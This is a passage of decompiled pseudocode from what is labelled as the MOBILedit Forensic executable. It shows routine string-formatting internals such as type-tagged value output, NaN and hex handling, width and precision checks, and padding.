      if ((ulonglong)puVar10[3] < puVar10[2] + 1) {
        puStack_230 = (undefined *)0x14042b10d;
        (**(code **)*puVar10)(puVar10);
      }
      *(char *)(puVar10[2] + puVar10[1]) = cVar2;
      puVar10[2] = puVar10[2] + 1;
      cVar2 = *pcVar11;
    }
    break;
  case 6:
    puVar10 = (undefined8 *)*param_3;
    uVar3 = param_1[8];
    if ((ulonglong)puVar10[3] < puVar10[2] + 1) {
      puStack_230 = (undefined *)0x14042b143;
      (**(code **)*puVar10)(puVar10);
    }
    *(undefined1 *)(puVar10[1] + puVar10[2]) = uVar3;
    puVar10[2] = puVar10[2] + 1;
    break;
  case 7:
    fVar1 = *(float *)(param_1 + 8);
    puVar10 = (undefined8 *)*param_3;
    if (NAN(fVar1)) {
      puStack_230 = (undefined *)0x14042b173;
      iVar4 = _fdsign(fVar1);
      pcVar11 = local_1c0;
      if (iVar4 != 0) {
        local_1c0[0] = '-';
        pcVar11 = local_1c0 + 1;
      }
      pcVar11[0] = 'n';
      pcVar11[1] = 'a';
      pcVar12 = pcVar11 + 3;
      pcVar11[2] = 'n';
      if (pcVar12 == local_1c0) goto LAB_14042b1ad;
    }
    else {
LAB_14042b1ad:
      puStack_230 = (undefined *)0x14042b1c3;
      plVar6 = FUN_140447510((longlong *)&local_1f8,local_1c0,local_1a8,(uint)fVar1);
      pcVar12 = (char *)*plVar6;
    }
    for (pcVar11 = local_1c0; pcVar11 != pcVar12; pcVar11 = pcVar11 + 1) {
      cVar2 = *pcVar11;
      if ((ulonglong)puVar10[3] < puVar10[2] + 1) {
        puStack_230 = (undefined *)0x14042b1f9;
        (**(code **)*puVar10)(puVar10);
      }
      *(char *)(puVar10[2] + puVar10[1]) = cVar2;
      puVar10[2] = puVar10[2] + 1;
    }
    break;
  case 8:
    puVar10 = (undefined8 *)*param_3;
    if (NAN(*(double *)(param_1 + 8))) {
      puStack_230 = (undefined *)0x14042b232;
      iVar4 = _dsign(SUB84(*(double *)(param_1 + 8),0));
      pcVar11 = local_1a8;
      if (iVar4 != 0) {
        local_1a8[0] = '-';
        pcVar11 = local_1a8 + 1;
      }
      pcVar11[0] = 'n';
      pcVar11[1] = 'a';
      pcVar11[2] = 'n';
      pcVar12 = pcVar11 + 3;
      if (pcVar11 + 3 == local_1a8) goto LAB_14042b268;
    }
    else {
LAB_14042b268:
      local_200 = 0;
      local_208 = 0;
      puStack_230 = (undefined *)0x14042b287;
      FUN_1404227c0((longlong *)&local_1f8,local_1a8,local_190);
      pcVar12 = local_1f8;
    }
    for (pcVar11 = local_1a8; pcVar11 != pcVar12; pcVar11 = pcVar11 + 1) {
      cVar2 = *pcVar11;
      if ((ulonglong)puVar10[3] < puVar10[2] + 1) {
        puStack_230 = (undefined *)0x14042b2b9;
        (**(code **)*puVar10)(puVar10);
      }
      *(char *)(puVar10[2] + puVar10[1]) = cVar2;
      puVar10[2] = puVar10[2] + 1;
    }
    break;
  case 9:
    puVar10 = (undefined8 *)*param_3;
    if (NAN(*(double *)(param_1 + 8))) {
      puStack_230 = (undefined *)0x14042b2f2;
      iVar4 = _ldsign(SUB84(*(double *)(param_1 + 8),0));
      pcVar11 = local_190;
      if (iVar4 != 0) {
        local_190[0] = '-';
        pcVar11 = local_190 + 1;
      }
      pcVar11[0] = 'n';
      pcVar11[1] = 'a';
      pcVar11[2] = 'n';
      pcVar12 = pcVar11 + 3;
      if (pcVar11 + 3 == local_190) goto LAB_14042b328;
    }
    else {
LAB_14042b328:
      local_200 = 0;
      local_208 = 0;
      puStack_230 = (undefined *)0x14042b347;
      FUN_1404227c0((longlong *)&local_1f8,local_190,local_178);
      pcVar12 = local_1f8;
    }
    for (pcVar11 = local_190; pcVar11 != pcVar12; pcVar11 = pcVar11 + 1) {
      cVar2 = *pcVar11;
      if ((ulonglong)puVar10[3] < puVar10[2] + 1) {
        puStack_230 = (undefined *)0x14042b379;
        (**(code **)*puVar10)(puVar10);
      }
      *(char *)(puVar10[2] + puVar10[1]) = cVar2;
      puVar10[2] = puVar10[2] + 1;
    }
    break;
  case 10:
    puVar10 = (undefined8 *)*param_3;
    _Src = local_48;
    uVar7 = *(ulonglong *)(param_1 + 8);
    do {
      _Src = (ulonglong *)((longlong)_Src + -1);
      uVar5 = (uint)uVar7;
      uVar7 = uVar7 >> 4;
      *(char *)_Src = "0123456789abcdefghijklmnopqrstuvwxyz"[uVar5 & 0xf];
    } while (uVar7 != 0);
    _Size_00 = (longlong)local_48 - (longlong)_Src;
    if ((longlong)_Size_00 < 0x19) {
      puStack_230 = (undefined *)0x14042b3ef;
      memcpy(local_148,_Src,_Size_00);
      pcVar11 = local_148 + _Size_00;
    }
    else {
      pcVar11 = local_130;
    }
    if ((ulonglong)puVar10[3] < puVar10[2] + 1) {
      puStack_230 = (undefined *)0x14042b40b;
      (**(code **)*puVar10)(puVar10);
    }
    *(undefined1 *)(puVar10[2] + puVar10[1]) = 0x30;
    puVar10[2] = puVar10[2] + 1;
    if ((ulonglong)puVar10[3] < puVar10[2] + 1) {
      puStack_230 = (undefined *)0x14042b430;
      (**(code **)*puVar10)(puVar10);
    }
    *(undefined1 *)(puVar10[2] + puVar10[1]) = 0x78;
    lVar9 = puVar10[2] + 1;
    puVar10[2] = lVar9;
    for (pcVar12 = local_148; pcVar12 != pcVar11; pcVar12 = pcVar12 + 1) {
      cVar2 = *pcVar12;
      if ((ulonglong)puVar10[3] < lVar9 + 1U) {
        puStack_230 = (undefined *)0x14042b475;
        (**(code **)*puVar10)(puVar10);
      }
      *(char *)(puVar10[2] + puVar10[1]) = cVar2;
      puVar10[2] = puVar10[2] + 1;
      lVar9 = puVar10[2];
    }
    break;
  case 0xb:
    pcVar11 = *(char **)(param_1 + 8);
    puVar10 = (undefined8 *)*param_3;
    if (pcVar11 == (char *)0x0) {
                    // WARNING: Subroutine does not return
      puStack_230 = &UNK_14042b58f;
      FUN_14043e170("String pointer is null.");
    }
    cVar2 = *pcVar11;
    while (cVar2 != '\0') {
      cVar2 = *pcVar11;
      pcVar11 = pcVar11 + 1;
      if ((ulonglong)puVar10[3] < puVar10[2] + 1) {
        puStack_230 = (undefined *)0x14042b4cd;
        (**(code **)*puVar10)(puVar10);
      }
      *(char *)(puVar10[1] + puVar10[2]) = cVar2;
      puVar10[2] = puVar10[2] + 1;
      cVar2 = *pcVar11;
    }
    break;
  case 0xc:
    puVar13 = *(undefined1 **)(param_1 + 8);
    puVar10 = (undefined8 *)*param_3;
    puVar14 = puVar13 + *(longlong *)(param_1 + 0x10);
    for (; puVar13 != puVar14; puVar13 = puVar13 + 1) {
      uVar3 = *puVar13;
      if ((ulonglong)puVar10[3] < puVar10[2] + 1) {
        puStack_230 = (undefined *)0x14042b519;
        (**(code **)*puVar10)(puVar10);
      }
      *(undefined1 *)(puVar10[2] + puVar10[1]) = uVar3;
      puVar10[2] = puVar10[2] + 1;
    }
    break;
  case 0xd:
    local_1f8 = (char *)*param_3;
    local_1f0 = (undefined4)param_3[1];
    uStack_1ec = *(undefined4 *)((longlong)param_3 + 0xc);
    uStack_1e8 = (undefined4)param_3[2];
    uStack_1e4 = *(undefined4 *)((longlong)param_3 + 0x14);
    local_1e0 = param_3[3];
    puStack_230 = (undefined *)0x14042b56f;
    (**(code **)(param_1 + 0x10))(param_3[4],&local_1f8,*(undefined8 *)(param_1 + 8));
    *param_2 = (longlong)local_1f8;
    return param_2;
  default:
                    // WARNING: Subroutine does not return
    puStack_230 = &UNK_14042b582;
    _invalid_parameter_noinfo_noreturn();
  }
  *param_2 = (longlong)puVar10;
  return param_2;
}


/* [VA: 0x14042b5d0 | MOBILeditForensic.exe.c:686211] */
void FUN_14042b5d0(longlong param_1)

{
                    // WARNING: Could not recover jumptable at 0x00014042b5ea. Too many branches
                    // WARNING: Treating indirect jump as call
  (*(code *)(switchD_1412cd9d7::caseD_b.e_magic + *(uint *)(&LAB_14042b654 + param_1 * 4)))();
  return;
}


/* [VA: 0x14042b670 | MOBILeditForensic.exe.c:686222] */
void FUN_14042b670(longlong param_1)

{
                    // WARNING: Could not recover jumptable at 0x00014042b68a. Too many branches
                    // WARNING: Treating indirect jump as call
  (*(code *)(switchD_1412cd9d7::caseD_b.e_magic + *(uint *)(&DAT_14042b728 + param_1 * 4)))();
  return;
}


/* [VA: 0x14042b740 | MOBILeditForensic.exe.c:686233] */
ulonglong FUN_14042b740(undefined1 *param_1)

{
  ulonglong uVar1;
  
  switch(*param_1) {
  case 0:
                    // WARNING: Subroutine does not return
    FUN_14041e810();
  case 1:
    uVar1 = (ulonglong)*(int *)(param_1 + 8);
    if (*(int *)(param_1 + 8) < 0) {
LAB_14042b7a1:
                    // WARNING: Subroutine does not return
      FUN_14043e170("Negative precision.");
    }
    break;
  case 2:
    return (ulonglong)*(uint *)(param_1 + 8);
  case 3:
    uVar1 = *(ulonglong *)(param_1 + 8);
    if ((longlong)uVar1 < 0) goto LAB_14042b7a1;
    break;
  case 4:
    return *(ulonglong *)(param_1 + 8);
  case 5:
                    // WARNING: Subroutine does not return
    FUN_14041ee70();
  case 6:
                    // WARNING: Subroutine does not return
    FUN_14041d920();
  case 7:
                    // WARNING: Subroutine does not return
    FUN_14041de80();
  case 8:
                    // WARNING: Subroutine does not return
    FUN_14041e010();
  case 9:
                    // WARNING: Subroutine does not return
    FUN_14041e1a0();
  case 10:
                    // WARNING: Subroutine does not return
    FUN_14041e6b0();
  case 0xb:
                    // WARNING: Subroutine does not return
    FUN_14041e360();
  case 0xc:
                    // WARNING: Subroutine does not return
    FUN_14041e960();
  case 0xd:
                    // WARNING: Subroutine does not return
    FUN_14041e9a0();
  default:
                    // WARNING: Subroutine does not return
    _invalid_parameter_noinfo_noreturn();
  }
  return uVar1;
}


/* [VA: 0x14042b880 | MOBILeditForensic.exe.c:686294] */
ulonglong FUN_14042b880(undefined1 *param_1)

{
  ulonglong uVar1;
  
  switch(*param_1) {
  case 0:
                    // WARNING: Subroutine does not return
    FUN_14041e830();
  case 1:
    uVar1 = (ulonglong)*(int *)(param_1 + 8);
    if (*(int *)(param_1 + 8) < 0) {
LAB_14042b8e1:
                    // WARNING: Subroutine does not return
      FUN_14043e170("Negative width.");
    }
    break;
  case 2:
    return (ulonglong)*(uint *)(param_1 + 8);
  case 3:
    uVar1 = *(ulonglong *)(param_1 + 8);
    if ((longlong)uVar1 < 0) goto LAB_14042b8e1;
    break;
  case 4:
    return *(ulonglong *)(param_1 + 8);
  case 5:
                    // WARNING: Subroutine does not return
    FUN_14041ee90();
  case 6:
                    // WARNING: Subroutine does not return
    FUN_14041d940();
  case 7:
                    // WARNING: Subroutine does not return
    FUN_14041dea0();
  case 8:
                    // WARNING: Subroutine does not return
    FUN_14041e030();
  case 9:
                    // WARNING: Subroutine does not return
    FUN_14041e1c0();
  case 10:
                    // WARNING: Subroutine does not return
    FUN_14041e6d0();
  case 0xb:
                    // WARNING: Subroutine does not return
    FUN_14041e380();
  case 0xc:
                    // WARNING: Subroutine does not return
    FUN_14041e980();
  case 0xd:
                    // WARNING: Subroutine does not return
    FUN_14041e9c0();
  default:
                    // WARNING: Subroutine does not return
    _invalid_parameter_noinfo_noreturn();
  }
  return uVar1;
}


/* [VA: 0x14042b9c0 | MOBILeditForensic.exe.c:686355] */
undefined8 *
FUN_14042b9c0(undefined8 *param_1,undefined1 *param_2,undefined1 *param_3,undefined8 *param_4)

{
  undefined1 uVar1;
  
  if (param_2 == param_3) {
    *param_1 = param_4;
  }
  else {
    do {
      uVar1 = *param_2;
      if ((ulonglong)param_4[3] < param_4[2] + 1) {
        (**(code **)*param_4)(param_4);
      }
      param_2 = param_2 + 1;
      *(undefined1 *)(param_4[2] + param_4[1]) = uVar1;
      param_4[2] = param_4[2] + 1;
    } while (param_2 != param_3);
    *param_1 = param_4;
  }
  return param_1;
}


/* [VA: 0x14042ba50 | MOBILeditForensic.exe.c:686381] */
longlong *
FUN_14042ba50(longlong *param_1,undefined8 *param_2,int param_3,int *param_4,char param_5,
             undefined8 *param_6)

{
  undefined1 *puVar1;
  undefined1 uVar2;
  int iVar3;
  undefined8 *puVar4;
  undefined1 *puVar5;
  int iVar6;
  ulonglong uVar7;
  longlong *plVar8;
  undefined1 *puVar9;
  char cVar10;
  int iVar11;
  undefined8 local_res8;
  
  iVar3 = *param_4;
  iVar11 = 0;
  cVar10 = *(char *)((longlong)param_4 + 9);
  if (*(char *)((longlong)param_4 + 9) == '\0') {
    cVar10 = param_5;
  }
  iVar6 = 0;
  if (param_3 < iVar3) {
    if (cVar10 != '\x01') {
      if (cVar10 == '\x02') {
        iVar6 = iVar3 - param_3;
      }
      else {
        iVar6 = 0;
        if (cVar10 == '\x03') {
          iVar6 = (iVar3 - param_3) / 2;
          iVar11 = (iVar3 - iVar6) - param_3;
        }
      }
      goto LAB_14042bac0;
    }
    uVar7 = (ulonglong)*(byte *)((longlong)param_4 + 0xe);
    iVar11 = iVar3 - param_3;
  }
  else {
LAB_14042bac0:
    uVar7 = (ulonglong)*(byte *)((longlong)param_4 + 0xe);
    puVar1 = (undefined1 *)((longlong)param_4 + 0xf);
    if (0 < iVar6) {
      puVar9 = puVar1 + uVar7;
      puVar5 = puVar1;
      do {
        for (; puVar5 != puVar9; puVar5 = puVar5 + 1) {
          uVar2 = *puVar5;
          if ((ulonglong)param_2[3] < param_2[2] + 1) {
            (**(code **)*param_2)(param_2);
          }
          *(undefined1 *)(param_2[2] + param_2[1]) = uVar2;
          param_2[2] = param_2[2] + 1;
        }
        iVar6 = iVar6 + -1;
        puVar5 = puVar1;
      } while (0 < iVar6);
      goto LAB_14042bb38;
    }
  }
  puVar9 = (undefined1 *)((longlong)param_4 + uVar7 + 0xf);
LAB_14042bb38:
  plVar8 = FUN_140438130(param_6,&local_res8,param_2);
  puVar4 = (undefined8 *)*plVar8;
  for (; puVar1 = (undefined1 *)((longlong)param_4 + 0xf), 0 < iVar11; iVar11 = iVar11 + -1) {
    for (; puVar1 != puVar9; puVar1 = puVar1 + 1) {
      uVar2 = *puVar1;
      if ((ulonglong)puVar4[3] < puVar4[2] + 1) {
        (**(code **)*puVar4)(puVar4);
      }
      *(undefined1 *)(puVar4[2] + puVar4[1]) = uVar2;
      puVar4[2] = puVar4[2] + 1;
    }
  }
  *param_1 = (longlong)puVar4;
  return param_1;
}


/* [VA: 0x14042bbc0 | MOBILeditForensic.exe.c:686465] */
longlong *
FUN_14042bbc0(longlong *param_1,undefined8 *param_2,int param_3,int *param_4,char param_5,
             undefined8 *param_6)

{
  undefined1 *puVar1;
  undefined1 uVar2;
  int iVar3;
  undefined8 *puVar4;
  undefined1 *puVar5;
  int iVar6;
  ulonglong uVar7;
  longlong *plVar8;
  undefined1 *puVar9;
  char cVar10;
  int iVar11;
  undefined8 local_res8;
  
  iVar3 = *param_4;
  iVar11 = 0;
  cVar10 = *(char *)((longlong)param_4 + 9);
  if (*(char *)((longlong)param_4 + 9) == '\0') {
    cVar10 = param_5;
  }
  iVar6 = 0;
  if (param_3 < iVar3) {
    if (cVar10 != '\x01') {
      if (cVar10 == '\x02') {
        iVar6 = iVar3 - param_3;
      }
      else {
        iVar6 = 0;
        if (cVar10 == '\x03') {
          iVar6 = (iVar3 - param_3) / 2;
          iVar11 = (iVar3 - iVar6) - param_3;
        }
      }
      goto LAB_14042bc30;
    }
    uVar7 = (ulonglong)*(byte *)((longlong)param_4 + 0xe);
    iVar11 = iVar3 - param_3;
  }
  else {
LAB_14042bc30:
    uVar7 = (ulonglong)*(byte *)((longlong)param_4 + 0xe);
    puVar1 = (undefined1 *)((longlong)param_4 + 0xf);
    if (0 < iVar6) {
      puVar9 = puVar1 + uVar7;
      puVar5 = puVar1;
      do {
        for (; puVar5 != puVar9; puVar5 = puVar5 + 1) {
          uVar2 = *puVar5;
          if ((ulonglong)param_2[3] < param_2[2] + 1) {
            (**(code **)*param_2)(param_2);
          }
          *(undefined1 *)(param_2[2] + param_2[1]) = uVar2;
          param_2[2] = param_2[2] + 1;
        }
        iVar6 = iVar6 + -1;
        puVar5 = puVar1;
      } while (0 < iVar6);
      goto LAB_14042bca8;
    }
  }
  puVar9 = (undefined1 *)((longlong)param_4 + uVar7 + 0xf);
LAB_14042bca8:
  plVar8 = FUN_1404382c0(param_6,&local_res8,param_2);
  puVar4 = (undefined8 *)*plVar8;
  for (; puVar1 = (undefined1 *)((longlong)param_4 + 0xf), 0 < iVar11; iVar11 = iVar11 + -1) {
    for (; puVar1 != puVar9; puVar1 = puVar1 + 1) {
      uVar2 = *puVar1;
      if ((ulonglong)puVar4[3] < puVar4[2] + 1) {
        (**(code **)*puVar4)(puVar4);
      }
      *(undefined1 *)(puVar4[2] + puVar4[1]) = uVar2;
      puVar4[2] = puVar4[2] + 1;
    }
  }
  *param_1 = (longlong)puVar4;
  return param_1;
}


/* [VA: 0x14042bd30 | MOBILeditForensic.exe.c:686549] */
longlong *
FUN_14042bd30(longlong *param_1,undefined8 *param_2,int param_3,int *param_4,char param_5,
             undefined8 *param_6)

{
  undefined1 *puVar1;
  undefined1 uVar2;
  int iVar3;
  undefined8 *puVar4;
  undefined1 *puVar5;
  int iVar6;
  ulonglong uVar7;
  longlong *plVar8;
  undefined1 *puVar9;
  char cVar10;
  int iVar11;
  undefined8 local_res8;
  
  iVar3 = *param_4;
  iVar11 = 0;
  cVar10 = *(char *)((longlong)param_4 + 9);
  if (*(char *)((longlong)param_4 + 9) == '\0') {
    cVar10 = param_5;
  }
  iVar6 = 0;
  if (param_3 < iVar3) {
    if (cVar10 != '\x01') {
      if (cVar10 == '\x02') {
        iVar6 = iVar3 - param_3;
      }
      else {
        iVar6 = 0;
        if (cVar10 == '\x03') {
          iVar6 = (iVar3 - param_3) / 2;
          iVar11 = (iVar3 - iVar6) - param_3;
        }
      }
      goto LAB_14042bda0;
    }
    uVar7 = (ulonglong)*(byte *)((longlong)param_4 + 0xe);
    iVar11 = iVar3 - param_3;
  }
  else {
LAB_14042bda0:
    uVar7 = (ulonglong)*(byte *)((longlong)param_4 + 0xe);
    puVar1 = (undefined1 *)((longlong)param_4 + 0xf);
    if (0 < iVar6) {
      puVar9 = puVar1 + uVar7;
      puVar5 = puVar1;
      do {
        for (; puVar5 != puVar9; puVar5 = puVar5 + 1) {
          uVar2 = *puVar5;
          if ((ulonglong)param_2[3] < param_2[2] + 1) {
            (**(code **)*param_2)(param_2);
          }
          *(undefined1 *)(param_2[2] + param_2[1]) = uVar2;
          param_2[2] = param_2[2] + 1;
        }
        iVar6 = iVar6 + -1;
        puVar5 = puVar1;
      } while (0 < iVar6);
      goto LAB_14042be18;
    }
  }
  puVar9 = (undefined1 *)((longlong)param_4 + uVar7 + 0xf);
LAB_14042be18:
  plVar8 = FUN_140438640(param_6,&local_res8,param_2);
  puVar4 = (undefined8 *)*plVar8;
  for (; puVar1 = (undefined1 *)((longlong)param_4 + 0xf), 0 < iVar11; iVar11 = iVar11 + -1) {
    for (; puVar1 != puVar9; puVar1 = puVar1 + 1) {
      uVar2 = *puVar1;
      if ((ulonglong)puVar4[3] < puVar4[2] + 1) {
        (**(code **)*puVar4)(puVar4);
      }
      *(undefined1 *)(puVar4[2] + puVar4[1]) = uVar2;
      puVar4[2] = puVar4[2] + 1;
    }
  }
  *param_1 = (longlong)puVar4;
  return param_1;
}


/* [VA: 0x14042bea0 | MOBILeditForensic.exe.c:686633] */
longlong *
FUN_14042bea0(longlong *param_1,undefined8 *param_2,int param_3,int *param_4,char param_5,
             undefined8 *param_6)

{
  undefined1 *puVar1;
  undefined1 uVar2;
  int iVar3;
  undefined8 *puVar4;
  undefined1 *puVar5;
  int iVar6;
  ulonglong uVar7;
  longlong *plVar8;
  undefined1 *puVar9;
  char cVar10;
  int iVar11;
  undefined8 local_res8;
  
  iVar3 = *param_4;
  iVar11 = 0;
  cVar10 = *(char *)((longlong)param_4 + 9);
  if (*(char *)((longlong)param_4 + 9) == '\0') {
    cVar10 = param_5;
  }
  iVar6 = 0;
  if (param_3 < iVar3) {
    if (cVar10 != '\x01') {
      if (cVar10 == '\x02') {
        iVar6 = iVar3 - param_3;
      }
      else {
        iVar6 = 0;
        if (cVar10 == '\x03') {
          iVar6 = (iVar3 - param_3) / 2;
          iVar11 = (iVar3 - iVar6) - param_3;
        }
      }
      goto LAB_14042bf10;
    }
    uVar7 = (ulonglong)*(byte *)((longlong)param_4 + 0xe);
    iVar11 = iVar3 - param_3;
  }
  else {
LAB_14042bf10:
    uVar7 = (ulonglong)*(byte *)((longlong)param_4 + 0xe);
    puVar1 = (undefined1 *)((longlong)param_4 + 0xf);
    if (0 < iVar6) {
      puVar9 = puVar1 + uVar7;
      puVar5 = puVar1;
      do {
        for (; puVar5 != puVar9; puVar5 = puVar5 + 1) {
          uVar2 = *puVar5;
          if ((ulonglong)param_2[3] < param_2[2] + 1) {
            (**(code **)*param_2)(param_2);
          }
          *(undefined1 *)(param_2[2] + param_2[1]) = uVar2;
          param_2[2] = param_2[2] + 1;
        }
        iVar6 = iVar6 + -1;
        puVar5 = puVar1;
      } while (0 < iVar6);
      goto LAB_14042bf88;
    }
  }
  puVar9 = (undefined1 *)((longlong)param_4 + uVar7 + 0xf);
LAB_14042bf88:
  plVar8 = FUN_1404389c0(param_6,&local_res8,param_2);
  puVar4 = (undefined8 *)*plVar8;
  for (; puVar1 = (undefined1 *)((longlong)param_4 + 0xf), 0 < iVar11; iVar11 = iVar11 + -1) {
    for (; puVar1 != puVar9; puVar1 = puVar1 + 1) {
      uVar2 = *puVar1;
      if ((ulonglong)puVar4[3] < puVar4[2] + 1) {
        (**(code **)*puVar4)(puVar4);
      }
      *(undefined1 *)(puVar4[2] + puVar4[1]) = uVar2;
      puVar4[2] = puVar4[2] + 1;
    }
  }
  *param_1 = (longlong)puVar4;
  return param_1;
}


/* [VA: 0x14042c010 | MOBILeditForensic.exe.c:686717] */
longlong *
FUN_14042c010(longlong *param_1,undefined8 *param_2,int param_3,int *param_4,char param_5,
             longlong *param_6)

{
  undefined1 *puVar1;
  undefined1 uVar2;
  int iVar3;
  undefined8 *puVar4;
  undefined1 *puVar5;
  int iVar6;
  ulonglong uVar7;
  longlong *plVar8;
  undefined1 *puVar9;
  char cVar10;
  int iVar11;
  undefined8 local_res8;
  
  iVar3 = *param_4;
  iVar11 = 0;
  cVar10 = *(char *)((longlong)param_4 + 9);
  if (*(char *)((longlong)param_4 + 9) == '\0') {
    cVar10 = param_5;
  }
  iVar6 = 0;
  if (param_3 < iVar3) {
    if (cVar10 != '\x01') {
      if (cVar10 == '\x02') {
        iVar6 = iVar3 - param_3;
      }
      else {
        iVar6 = 0;
        if (cVar10 == '\x03') {
          iVar6 = (iVar3 - param_3) / 2;
          iVar11 = (iVar3 - iVar6) - param_3;
        }
      }
      goto LAB_14042c080;
    }
    uVar7 = (ulonglong)*(byte *)((longlong)param_4 + 0xe);
    iVar11 = iVar3 - param_3;
  }
  else {
LAB_14042c080:
    uVar7 = (ulonglong)*(byte *)((longlong)param_4 + 0xe);
    puVar1 = (undefined1 *)((longlong)param_4 + 0xf);
    if (0 < iVar6) {
      puVar9 = puVar1 + uVar7;
      puVar5 = puVar1;
      do {
        for (; puVar5 != puVar9; puVar5 = puVar5 + 1) {
          uVar2 = *puVar5;
          if ((ulonglong)param_2[3] < param_2[2] + 1) {
            (**(code **)*param_2)(param_2);
          }
          *(undefined1 *)(param_2[2] + param_2[1]) = uVar2;
          param_2[2] = param_2[2] + 1;
        }
        iVar6 = iVar6 + -1;
        puVar5 = puVar1;
      } while (0 < iVar6);
      goto LAB_14042c0f8;
    }
  }
  puVar9 = (undefined1 *)((longlong)param_4 + uVar7 + 0xf);
LAB_14042c0f8:
  plVar8 = FUN_140438d40(param_6,&local_res8,param_2);
  puVar4 = (undefined8 *)*plVar8;
  for (; puVar1 = (undefined1 *)((longlong)param_4 + 0xf), 0 < iVar11; iVar11 = iVar11 + -1) {
    for (; puVar1 != puVar9; puVar1 = puVar1 + 1) {
      uVar2 = *puVar1;
      if ((ulonglong)puVar4[3] < puVar4[2] + 1) {
        (**(code **)*puVar4)(puVar4);
      }
      *(undefined1 *)(puVar4[2] + puVar4[1]) = uVar2;
      puVar4[2] = puVar4[2] + 1;
    }
  }
  *param_1 = (longlong)puVar4;
  return param_1;
}


/* [VA: 0x14042c180 | MOBILeditForensic.exe.c:686801] */
longlong *
FUN_14042c180(longlong *param_1,undefined8 *param_2,int param_3,int *param_4,char param_5,
             longlong *param_6)

{
  undefined1 *puVar1;
  undefined1 uVar2;
  int iVar3;
  undefined8 *puVar4;
  undefined1 *puVar5;
  int iVar6;
  ulonglong uVar7;
  longlong *plVar8;
  undefined1 *puVar9;
  char cVar10;
  int iVar11;
  undefined8 local_res8;
  
  iVar3 = *param_4;
  iVar11 = 0;
  cVar10 = *(char *)((longlong)param_4 + 9);
  if (*(char *)((longlong)param_4 + 9) == '\0') {
    cVar10 = param_5;
  }
  iVar6 = 0;
  if (param_3 < iVar3) {
    if (cVar10 != '\x01') {
      if (cVar10 == '\x02') {
        iVar6 = iVar3 - param_3;
      }
      else {
        iVar6 = 0;
        if (cVar10 == '\x03') {
          iVar6 = (iVar3 - param_3) / 2;
          iVar11 = (iVar3 - iVar6) - param_3;
        }
      }
      goto LAB_14042c1f0;
    }
    uVar7 = (ulonglong)*(byte *)((longlong)param_4 + 0xe);
    iVar11 = iVar3 - param_3;
  }
  else {
LAB_14042c1f0:
    uVar7 = (ulonglong)*(byte *)((longlong)param_4 + 0xe);
    puVar1 = (undefined1 *)((longlong)param_4 + 0xf);
    if (0 < iVar6) {
      puVar9 = puVar1 + uVar7;
      puVar5 = puVar1;
      do {
        for (; puVar5 != puVar9; puVar5 = puVar5 + 1) {
          uVar2 = *puVar5;
          if ((ulonglong)param_2[3] < param_2[2] + 1) {
            (**(code **)*param_2)(param_2);
          }
          *(undefined1 *)(param_2[2] + param_2[1]) = uVar2;
          param_2[2] = param_2[2] + 1;
        }
        iVar6 = iVar6 + -1;
        puVar5 = puVar1;
      } while (0 < iVar6);
      goto LAB_14042c268;
    }
  }
  puVar9 = (undefined1 *)((longlong)param_4 + uVar7 + 0xf);
LAB_14042c268:
  plVar8 = FUN_140438f50(param_6,&local_res8,param_2);
  puVar4 = (undefined8 *)*plVar8;
  for (; puVar1 = (undefined1 *)((longlong)param_4 + 0xf), 0 < iVar11; iVar11 = iVar11 + -1) {
    for (; puVar1 != puVar9; puVar1 = puVar1 + 1) {
      uVar2 = *puVar1;
      if ((ulonglong)puVar4[3] < puVar4[2] + 1) {
        (**(code **)*puVar4)(puVar4);
      }
      *(undefined1 *)(puVar4[2] + puVar4[1]) = uVar2;
      puVar4[2] = puVar4[2] + 1;
    }
  }
  *param_1 = (longlong)puVar4;
  return param_1;
}


/* [VA: 0x14042c2f0 | MOBILeditForensic.exe.c:686885] */
longlong *
FUN_14042c2f0(longlong *param_1,undefined8 *param_2,int param_3,int *param_4,char param_5,
             longlong *param_6)

{
  undefined1 *puVar1;
  undefined1 uVar2;
  int iVar3;
  undefined8 *puVar4;
  undefined1 *puVar5;
  int iVar6;
  ulonglong uVar7;
  longlong *plVar8;
  undefined1 *puVar9;
  char cVar10;
  int iVar11;
  undefined8 local_res8;
  
  iVar3 = *param_4;
  iVar11 = 0;
  cVar10 = *(char *)((longlong)param_4 + 9);
  if (*(char *)((longlong)param_4 + 9) == '\0') {
    cVar10 = param_5;
  }
  iVar6 = 0;
  if (param_3 < iVar3) {
    if (cVar10 != '\x01') {
      if (cVar10 == '\x02') {
        iVar6 = iVar3 - param_3;
      }
      else {
        iVar6 = 0;
        if (cVar10 == '\x03') {
          iVar6 = (iVar3 - param_3) / 2;
          iVar11 = (iVar3 - iVar6) - param_3;
        }
      }
      goto LAB_14042c360;
    }
    uVar7 = (ulonglong)*(byte *)((longlong)param_4 + 0xe);
    iVar11 = iVar3 - param_3;
  }
  else {
LAB_14042c360:
    uVar7 = (ulonglong)*(byte *)((longlong)param_4 + 0xe);
    puVar1 = (undefined1 *)((longlong)param_4 + 0xf);
    if (0 < iVar6) {
      puVar9 = puVar1 + uVar7;
      puVar5 = puVar1;
      do {
        for (; puVar5 != puVar9; puVar5 = puVar5 + 1) {
          uVar2 = *puVar5;
          if ((ulonglong)param_2[3] < param_2[2] + 1) {
            (**(code **)*param_2)(param_2);
          }
          *(undefined1 *)(param_2[2] + param_2[1]) = uVar2;
          param_2[2] = param_2[2] + 1;
        }
        iVar6 = iVar6 + -1;
        puVar5 = puVar1;
      } while (0 < iVar6);
      goto LAB_14042c3d8;
    }
  }
  puVar9 = (undefined1 *)((longlong)param_4 + uVar7 + 0xf);
LAB_14042c3d8:
  plVar8 = FUN_1404391a0(param_6,&local_res8,param_2);
  puVar4 = (undefined8 *)*plVar8;
  for (; puVar1 = (undefined1 *)((longlong)param_4 + 0xf), 0 < iVar11; iVar11 = iVar11 + -1) {
    for (; puVar1 != puVar9; puVar1 = puVar1 + 1) {
      uVar2 = *puVar1;
      if ((ulonglong)puVar4[3] < puVar4[2] + 1) {
        (**(code **)*puVar4)(puVar4);
      }
      *(undefined1 *)(puVar4[2] + puVar4[1]) = uVar2;
      puVar4[2] = puVar4[2] + 1;
    }
  }
  *param_1 = (longlong)puVar4;
  return param_1;
}


/* [VA: 0x14042c460 | MOBILeditForensic.exe.c:686969] */
longlong *
FUN_14042c460(longlong *param_1,undefined8 *param_2,int param_3,int *param_4,char param_5,
             longlong *param_6)

{
  undefined1 *puVar1;
  undefined1 uVar2;
  int iVar3;
  undefined8 *puVar4;
  undefined1 *puVar5;
  int iVar6;
  ulonglong uVar7;
  longlong *plVar8;
  undefined1 *puVar9;
  char cVar10;
  int iVar11;
  undefined8 local_res8;
  
  iVar3 = *param_4;
  iVar11 = 0;
